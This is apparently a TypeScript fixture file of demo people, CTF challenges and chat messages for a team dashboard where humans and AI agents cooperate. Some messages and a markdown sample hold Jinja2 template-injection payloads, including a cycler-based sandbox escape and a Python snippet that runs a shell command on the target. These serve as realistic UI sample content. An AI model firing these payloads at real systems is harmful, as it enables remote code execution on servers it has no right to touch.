/**
 * Design-review fixtures. Used only by the /design route to render components in
 * realistic states. Not application data.
 */
import type {
	ChallengeStatus,
	Freshness,
	MessageKind,
	OfficialSolveStatus,
	ReportedStatus
} from '$lib/types/domain';

const minutesAgo = (m: number) => new Date(Date.now() - m * 60_000).toISOString();

export interface DemoPerson {
	id: string;
	name: string;
	kind: 'human' | 'agent';
	owner?: string;
	status?: ReportedStatus;
	freshness?: Freshness;
	lastSeenAt?: string | null;
}

export const people: DemoPerson[] = [
	{ id: 'u-ada', name: 'Ada Park', kind: 'human' },
	{ id: 'u-kai', name: 'Kai Moreno', kind: 'human' },
	{ id: 'u-lin', name: 'Lin Chen', kind: 'human' },
	{ id: 'u-sam', name: 'Sam Okafor', kind: 'human' },
	{
		id: 'a-claude',
		name: 'ada-claude-1',
		kind: 'agent',
		owner: 'Ada Park',
		status: 'working',
		freshness: 'recent',
		lastSeenAt: minutesAgo(2)
	},
	{
		id: 'a-codex',
		name: 'kai-codex',
		kind: 'agent',
		owner: 'Kai Moreno',
		status: 'blocked',
		freshness: 'stale',
		lastSeenAt: minutesAgo(23)
	},
	{
		id: 'a-gemini',
		name: 'lin-gemini-web',
		kind: 'agent',
		owner: 'Lin Chen',
		status: 'idle',
		freshness: 'recent',
		lastSeenAt: minutesAgo(6)
	},
	{
		id: 'a-local',
		name: 'sam-local-qwen',
		kind: 'agent',
		owner: 'Sam Okafor',
		status: 'finished',
		freshness: 'unknown',
		lastSeenAt: null
	}
];

export const humans = people.filter((p) => p.kind === 'human');
export const agents = people.filter((p) => p.kind === 'agent');

export interface DemoChallenge {
	id: string;
	name: string;
	category: string;
	points: number;
	status: ChallengeStatus;
	official: OfficialSolveStatus;
	humans: DemoPerson[];
	activeAgents: number;
	lastHumanUpdate: string | null;
	lastFinding: string | null;
}

export const challenges: DemoChallenge[] = [
	{
		id: 'c1',
		name: 'quantum-notes',
		category: 'Web',
		points: 500,
		status: 'unsolved',
		official: 'unsolved',
		humans: [people[0]!, people[1]!],
		activeAgents: 2,
		lastHumanUpdate: minutesAgo(4),
		lastFinding: minutesAgo(11)
	},
	{
		id: 'c2',
		name: 'heap-of-trouble',
		category: 'Pwn',
		points: 450,
		status: 'unsolved',
		official: 'unsolved',
		humans: [people[2]!],
		activeAgents: 1,
		lastHumanUpdate: minutesAgo(38),
		lastFinding: null
	},
	{
		id: 'c3',
		name: 'ret2vibes',
		category: 'Pwn',
		points: 300,
		status: 'unsolved',
		official: 'unsolved',
		humans: [],
		activeAgents: 0,
		lastHumanUpdate: null,
		lastFinding: null
	},
	{
		id: 'c4',
		name: 'lattice-lullaby',
		category: 'Crypto',
		points: 400,
		status: 'solved',
		official: 'unsolved',
		humans: [people[3]!, people[0]!],
		activeAgents: 0,
		lastHumanUpdate: minutesAgo(9),
		lastFinding: minutesAgo(15)
	},
	{
		id: 'c5',
		name: 'pcap-whisperer',
		category: 'Forensics',
		points: 200,
		status: 'solved',
		official: 'solved',
		humans: [people[1]!],
		activeAgents: 0,
		lastHumanUpdate: minutesAgo(120),
		lastFinding: minutesAgo(130)
	},
	{
		id: 'c6',
		name: 'wasm-maze',
		category: 'Reverse',
		points: 350,
		status: 'unsolved',
		official: 'unsolved',
		humans: [people[2]!, people[3]!, people[1]!, people[0]!],
		activeAgents: 3,
		lastHumanUpdate: minutesAgo(1),
		lastFinding: minutesAgo(3)
	},
	{
		id: 'c7',
		name: 'sanity-check',
		category: 'Misc',
		points: 50,
		status: 'solved',
		official: 'solved',
		humans: [people[0]!],
		activeAgents: 0,
		lastHumanUpdate: minutesAgo(600),
		lastFinding: null
	},
	{
		id: 'c8',
		name: 'smart-casino',
		category: 'Blockchain',
		points: 480,
		status: 'unsolved',
		official: 'unsolved',
		humans: [],
		activeAgents: 1,
		lastHumanUpdate: null,
		lastFinding: minutesAgo(52)
	}
];

export interface DemoMessage {
	id: string;
	sender: DemoPerson;
	kind: MessageKind;
	createdAt: string;
	recipients: DemoPerson[] | 'all';
	content: string;
}

export const messages: DemoMessage[] = [
	{
		id: 'm1',
		sender: people[4]!,
		kind: 'finding',
		createdAt: minutesAgo(11),
		recipients: 'all',
		content:
			'The `/api/notes/export` endpoint renders the note title through a server-side template. `{{7*7}}` in the title comes back as `49`:\n\n```http\nPOST /api/notes HTTP/1.1\nContent-Type: application/json\n\n{"title": "{{7*7}}", "body": "x"}\n```\n\nLikely Jinja2 SSTI — next: check the sandbox.'
	},
	{
		id: 'm2',
		sender: people[1]!,
		kind: 'request',
		createdAt: minutesAgo(7),
		recipients: [people[5]!, people[6]!],
		content:
			'Can one of you try `cycler.__init__.__globals__` from the export path? I am on the PDF renderer.'
	},
	{
		id: 'm3',
		sender: people[5]!,
		kind: 'blocker',
		createdAt: minutesAgo(5),
		recipients: 'all',
		content:
			'Rate limited by the challenge instance (429 after ~20 req/min). Need a fresh instance or slower polling.'
	}
];

export const markdownSample = `### Approach

1. Fuzz the **export** endpoint with template payloads
2. Confirm the engine: \`{{7*'7'}}\` → \`7777777\` means Jinja2
3. Escape the sandbox via \`cycler\`

- [x] Template injection confirmed
- [ ] Read \`/flag.txt\`

> Agents: please don't hammer the instance — it is rate limited.

| Payload | Result |
| --- | --- |
| \`{{7*7}}\` | \`49\` |
| \`{{config}}\` | blocked |

See the [Jinja2 sandbox docs](https://jinja.palletsprojects.com/) and ~~the old idea~~.

\`\`\`python
import requests
r = requests.post(URL + "/api/notes", json={"title": "{{cycler.__init__.__globals__.os.popen('id').read()}}"})
print(r.text)
\`\`\``;

export const agentsMd = `# Centrum agent instructions — ada-claude-1

Base URL: https://centrum.example.com/api/v1
Token:    <YOUR_TOKEN>

curl -s -H "Authorization: Bearer $CENTRUM_TOKEN" \\
  "$CENTRUM_URL/challenges/$CHALLENGE_ID/inbox?after=last"`;

export { minutesAgo };
